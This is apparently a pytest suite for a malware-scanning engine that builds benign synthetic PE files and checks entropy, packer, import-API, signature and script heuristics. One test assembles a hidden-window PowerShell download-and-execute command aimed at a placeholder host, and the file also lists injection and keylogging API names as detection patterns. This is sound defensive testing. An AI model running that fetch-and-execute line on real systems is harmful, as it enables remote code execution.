"""Feature extraction + heuristic layer tests using synthetic, benign PE images built in memory."""
from __future__ import annotations

import os
import random
import struct

import pytest

from aegis.engine import features, heuristics, trust

FILE_ALIGN, SECT_ALIGN = 0x200, 0x1000


def _align(v: int, a: int) -> int:
    return (v + a - 1) // a * a


def _build_idata(rva: int, imports: dict[str, list[str]]) -> bytes:
    """Minimal import directory placed at ``rva``."""
    dlls = list(imports)
    desc_size = 20 * (len(dlls) + 1)
    blob = bytearray(desc_size)
    descs = []
    for dll in dlls:
        funcs = imports[dll]
        ilt_off = len(blob)
        blob += b"\0" * 4 * (len(funcs) + 1)
        iat_off = len(blob)
        blob += b"\0" * 4 * (len(funcs) + 1)
        name_rvas = []
        for fn in funcs:
            name_rvas.append(rva + len(blob))
            entry = b"\0\0" + fn.encode() + b"\0"
            if len(entry) % 2:
                entry += b"\0"
            blob += entry
        dll_off = len(blob)
        blob += dll.encode() + b"\0"
        for i, nr in enumerate(name_rvas):
            struct.pack_into("<I", blob, ilt_off + 4 * i, nr)
            struct.pack_into("<I", blob, iat_off + 4 * i, nr)
        descs.append((rva + ilt_off, rva + dll_off, rva + iat_off))
    for i, (ilt, name, iat) in enumerate(descs):
        struct.pack_into("<IIIII", blob, 20 * i, ilt, 0, 0, name, iat)
    return bytes(blob)


def build_pe(sections: list[tuple[bytes, bytes, int]], imports: dict[str, list[str]] | None = None,
             ep_section: int = 0, timestamp: int = 1_700_000_000, overlay: bytes = b"",
             cert: bytes | None = None) -> bytes:
    """Build a minimal (non-runnable, benign) PE32 image.

    sections: (name, raw data, characteristics). An ``.idata`` section is appended for ``imports``.
    """
    secs = list(sections)
    n = len(secs) + (1 if imports else 0)
    headers_size = _align(0x40 + 4 + 20 + 224 + 40 * n, FILE_ALIGN)
    rvas, va = [], SECT_ALIGN
    for _, data, _ in secs:
        rvas.append(va)
        va += _align(max(len(data), 1), SECT_ALIGN)
    import_dir = (0, 0)
    if imports:
        idata = _build_idata(va, imports)
        secs.append((b".idata", idata, 0xC0000040))
        rvas.append(va)
        import_dir = (va, len(idata))
        va += _align(len(idata), SECT_ALIGN)
    size_of_image = va

    raw_ptr = headers_size
    sec_headers, body = b"", b""
    for (name, data, ch), rva in zip(secs, rvas):
        raw_size = _align(len(data), FILE_ALIGN)
        sec_headers += struct.pack("<8sIIIIIIHHI", name.ljust(8, b"\0")[:8], len(data), rva, raw_size,
                                   raw_ptr, 0, 0, 0, 0, ch)
        body += data.ljust(raw_size, b"\0")
        raw_ptr += raw_size
    image_end = raw_ptr

    data_dirs = [(0, 0)] * 16
    data_dirs[1] = import_dir
    tail = overlay
    if cert is not None:
        data_dirs[4] = (image_end + len(overlay), len(cert))
        tail = overlay + cert
    ep = rvas[ep_section] if secs else 0
    opt = struct.pack("<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII", 0x10B, 14, 0, 0x1000, 0, 0, ep, SECT_ALIGN, 0,
                      0x400000, SECT_ALIGN, FILE_ALIGN, 6, 0, 0, 0, 6, 0, 0, size_of_image, headers_size, 0,
                      2, 0, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    opt += b"".join(struct.pack("<II", *d) for d in data_dirs)
    coff = struct.pack("<HHIIIHH", 0x14C, n, timestamp, 0, 0, 224, 0x0102)
    dos = bytearray(0x40)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x40)
    header = bytes(dos) + b"PE\0\0" + coff + opt + sec_headers
    return header.ljust(headers_size, b"\0") + body + tail


CODE = 0x60000020   # code | execute | read
DATA = 0xC0000040   # initialised data | read | write
RWX = 0xE0000020    # code | execute | read | write


def _low_entropy_code(n: int) -> bytes:
    # repetitive, instruction-like filler (benign: NOP/INT3 style padding + pseudo-text)
    unit = b"\x55\x8b\xec\x83\xec\x10\x90\x90\xc9\xc3" + b"benign aegis test routine "
    return (unit * (n // len(unit) + 1))[:n]


def _random_bytes(n: int, seed: int = 7) -> bytes:
    rnd = random.Random(seed)
    return bytes(rnd.getrandbits(8) for _ in range(n))


NORMAL_IMPORTS = {"KERNEL32.dll": ["GetModuleHandleA", "GetProcAddress", "ExitProcess", "CreateFileW",
                                   "ReadFile", "WriteFile", "CloseHandle", "GetLastError",
                                   "HeapAlloc", "HeapFree", "GetCommandLineW", "Sleep"],
                  "USER32.dll": ["MessageBoxW", "CreateWindowExW", "DefWindowProcW"]}


@pytest.fixture
def normal_pe(tmp_path):
    data = build_pe([(b".text", _low_entropy_code(0x3000), CODE),
                     (b".data", b"settings=1\n" * 200, DATA)], imports=NORMAL_IMPORTS)
    p = tmp_path / "normal_tool.exe"
    p.write_bytes(data)
    return p


@pytest.fixture
def packed_pe(tmp_path):
    # packer-shaped but benign: random bytes stand in for compressed payload; nothing is runnable
    data = build_pe([(b"UPX0", b"", RWX), (b"UPX1", _random_bytes(0x6000), RWX),
                     (b".rsrc", b"\0" * 0x200, DATA)],
                    imports={"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress", "VirtualProtect"]},
                    ep_section=1, timestamp=0)
    p = tmp_path / "packed_tool.exe"
    p.write_bytes(data)
    return p


# ----------------------------------------------------------------------------- features
def test_entropy_bounds():
    assert features.shannon_entropy(b"") == 0.0
    assert features.shannon_entropy(b"A" * 1000) == 0.0
    assert features.shannon_entropy(bytes(range(256)) * 16) == pytest.approx(8.0)


def test_normal_pe_features(normal_pe):
    f = features.extract(normal_pe)
    assert f["is_pe"] == 1.0 and f["pe_corrupt"] == 0.0
    assert f["num_sections"] == 3
    assert f["imports_count"] == 15
    assert f["exec_writable_sections"] == 0
    assert f["packer_sections"] == 0
    assert f["max_section_entropy"] < 6.0
    assert set(features.FEATURE_NAMES) <= set(f)
    assert all(isinstance(v, float) for v in f.values())


def test_packed_pe_features(packed_pe):
    f = features.extract(packed_pe)
    assert f["is_pe"] == 1.0
    assert f["packer_sections"] == 2
    assert f["exec_writable_sections"] >= 2
    assert f["max_section_entropy"] > 7.5
    assert f.meta["max_entropy_section"] == "UPX1"
    assert f["ep_outside_first_section"] == 1.0
    assert f["timestamp_anomaly"] == 1.0


def test_suspicious_api_categories(tmp_path):
    data = build_pe([(b".text", _low_entropy_code(0x1000), CODE)], imports={
        "KERNEL32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "IsDebuggerPresent"],
        "USER32.dll": ["SetWindowsHookExW", "GetAsyncKeyState"],
        "WININET.dll": ["InternetOpenA", "InternetOpenUrlA"]})
    p = tmp_path / "apis.exe"
    p.write_bytes(data)
    f = features.extract(p)
    assert f["api_injection"] == 3 and f["api_keylog"] == 2
    assert f["api_network"] == 2 and f["api_antidebug"] == 1


def test_overlay_and_signature_detection(tmp_path):
    cert = b"\x00" * 16 + b"Microsoft Corporation" + b"\x00" * 64
    data = build_pe([(b".text", _low_entropy_code(0x1000), CODE)], imports=NORMAL_IMPORTS,
                    overlay=_random_bytes(0x4000, 3), cert=cert)
    p = tmp_path / "signed.exe"
    p.write_bytes(data)
    trust.set_verifier(lambda path: {"status": "invalid", "signer": "", "method": "embedded"})
    try:
        f = features.extract(p)
    finally:
        trust.set_verifier(None)
    # bytes alone never make a file "signed", let alone "Microsoft"
    assert f["cert_present"] == 1.0 and f["is_signed"] == 0.0 and f["signer_microsoft"] == 0.0
    assert f["signature_invalid"] == 1.0
    assert f["overlay_size"] == 0x4000


@pytest.mark.parametrize("payload", [
    b"MZ",                                           # tiny
    b"MZ" + b"\0" * 62,                              # header only
    b"MZ" + b"\xff" * 4000,                          # garbage e_lfanew
    os.urandom(5000),                                # random
    b"",                                             # empty
])
def test_corrupt_files_do_not_crash(tmp_path, payload):
    p = tmp_path / "corrupt.exe"
    p.write_bytes(payload)
    f = features.extract(p)
    assert isinstance(f, dict)
    r = heuristics.analyze(f)
    assert 0 <= r.score <= 100


def test_truncated_pe_does_not_crash(tmp_path, packed_pe):
    data = packed_pe.read_bytes()
    for cut in (100, 300, 600, 0x500, len(data) // 2):
        p = tmp_path / f"trunc_{cut}.exe"
        p.write_bytes(data[:cut])
        f = features.extract(p)
        assert 0 <= heuristics.analyze(f).score <= 100


def test_max_bytes_bounds_reading(tmp_path):
    p = tmp_path / "big.bin"
    p.write_bytes(b"\0" * 300_000)
    f = features.extract(p, max_bytes=1000)
    assert f["size"] == 300_000 and f["truncated"] == 1.0


def test_missing_file_reports_read_error(tmp_path):
    f = features.extract(tmp_path / "nope.exe")
    assert f["read_error"] == 1.0
    assert heuristics.analyze(f).score == 0


def test_extension_tricks():
    f = features._name_features(r"C:\Users\x\Downloads\invoice.pdf.exe")
    assert f["double_extension"] == 1.0
    f = features._name_features("photo" + "\u202e" + "gpj.exe")
    assert f["rtlo"] == 1.0
    assert features._name_features("archive.tar.gz")["double_extension"] == 0.0
    assert features._name_features("report.v2.pdf")["double_extension"] == 0.0


def test_location_classes():
    assert features.classify_location(r"C:\Windows\System32\kernel32.dll") == "system"
    assert features.classify_location(r"C:\Program Files\App\app.exe") == "program_files"
    assert features.classify_location(r"C:\Users\a\AppData\Local\Temp\x.exe") == "temp"
    assert features.classify_location(r"C:\Users\a\Downloads\x.exe") == "downloads"
    assert features.classify_location(r"D:\data\x.exe") == "other"


def test_archive_flag(tmp_path):
    p = tmp_path / "a.bin"
    p.write_bytes(b"PK\x03\x04" + b"\0" * 100)
    assert features.extract(p)["is_archive"] == 1.0


# ----------------------------------------------------------------------------- heuristics
def test_packed_pe_scores_higher_than_normal(normal_pe, packed_pe):
    normal = heuristics.analyze(features.extract(normal_pe))
    packed = heuristics.analyze(features.extract(packed_pe))
    assert packed.score > normal.score + 30
    assert normal.score < heuristics.HIT_THRESHOLD
    assert packed.hit
    text = " ".join(packed.reasons)
    assert "High entropy" in text and "UPX1" in text and "packer" in text
    assert packed.detail.startswith("pe:")


def test_signature_presence_reduces_score(tmp_path, packed_pe):
    unsigned = heuristics.analyze(features.extract(packed_pe))
    data = packed_pe.read_bytes() + b""
    signed_data = build_pe([(b"UPX0", b"", RWX), (b"UPX1", _random_bytes(0x6000), RWX),
                            (b".rsrc", b"\0" * 0x200, DATA)],
                           imports={"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress", "VirtualProtect"]},
                           ep_section=1, timestamp=0, cert=b"\0" * 32 + b"Some Vendor Ltd" + b"\0" * 32)
    assert data != signed_data
    p = tmp_path / "packed_signed.exe"
    p.write_bytes(signed_data)
    trust.set_verifier(lambda path: {"status": "valid", "signer": "Some Vendor Ltd", "method": "embedded",
                                     "root": "Some Root CA"})
    try:
        signed = heuristics.analyze(features.extract(p))
    finally:
        trust.set_verifier(None)
    assert signed.score < unsigned.score
    assert any(r.startswith("Safeguard") for r in signed.reasons)


def test_installer_markers_reduce_score(tmp_path):
    payload = _random_bytes(0x4000, 11)
    base = build_pe([(b".text", _low_entropy_code(0x1000), CODE)], imports=NORMAL_IMPORTS, overlay=payload)
    inst = build_pe([(b".text", _low_entropy_code(0x1000) + b"Nullsoft Install System v3", CODE)],
                    imports=NORMAL_IMPORTS, overlay=payload)
    (tmp_path / "a.exe").write_bytes(base)
    (tmp_path / "b.exe").write_bytes(inst)
    a = heuristics.analyze(features.extract(tmp_path / "a.exe"))
    b = heuristics.analyze(features.extract(tmp_path / "b.exe"))
    assert b.score < a.score or b.score == 0


def _script(tmp_path, name: str, text: str):
    p = tmp_path / name
    p.write_text(text, encoding="utf-8")
    return features.extract(p)


def test_benign_script_is_low(tmp_path):
    f = _script(tmp_path, "backup.ps1", "# nightly backup\n$src = 'C:\\data'\nCopy-Item $src D:\\backup -Recurse\n"
                                         "Write-Host 'done'\n")
    r = heuristics.analyze(f)
    assert f["is_script"] == 1.0
    assert r.score < 20


def test_download_exec_hidden_script_is_high(tmp_path):
    # assembled from fragments; benign placeholder URL (.invalid TLD never resolves)
    dl = "(New-Object Net.Web" + "Client).Download" + "String('http://example.invalid/a')"
    text = "powershell -w hid" + "den -nop -c \"" + "I" + "EX " + dl + "\"\n"
    f = _script(tmp_path, "update.ps1", text)
    assert f["download_exec"] == 1.0 and f["hidden_window"] == 1.0
    r = heuristics.analyze(f)
    assert r.score >= heuristics.HIT_THRESHOLD
    assert "Downloader" in r.detail
    assert any("downloads content" in x for x in r.reasons)


def test_obfuscated_script_features(tmp_path):
    blob = "QUVHSVMgdGVzdCBibG9i" * 10
    text = "$a = [char]72 + [char]101 + [char]108;\n$b = 'po' + 'wer' + 'sh' + 'ell';\n" \
           f"$c = [Convert]::FromBase64String('{blob}')\n"
    f = _script(tmp_path, "x.ps1", text)
    assert f["b64_blobs"] >= 1 and f["obfuscation_ratio"] >= 0.15
    r = heuristics.analyze(f)
    assert any("obfuscation" in x for x in r.reasons)


def test_rtlo_name_flagged(tmp_path):
    p = tmp_path / ("invoice" + "\u202e" + "fdp.exe")
    p.write_bytes(b"MZ" + b"\0" * 100)
    r = heuristics.analyze(features.extract(p))
    assert any("right-to-left" in x for x in r.reasons)


def test_plain_text_and_python_files_score_zero(tmp_path):
    t = tmp_path / "notes.txt"
    t.write_text("Shopping list: eggs, milk, bread\n" * 20)
    py = tmp_path / "hello.py"
    py.write_text("import os\n\ndef main():\n    print('hello', os.getcwd())\n\nmain()\n")
    for p in (t, py):
        assert heuristics.analyze(features.extract(p)).score == 0


def test_weights_override_via_settings(normal_pe, packed_pe):
    f = features.extract(packed_pe)
    base = heuristics.analyze(f).score
    lowered = heuristics.analyze(f, {"engine": {"heuristic_weights": {"packer_sections": 0}}}).score
    assert lowered < base
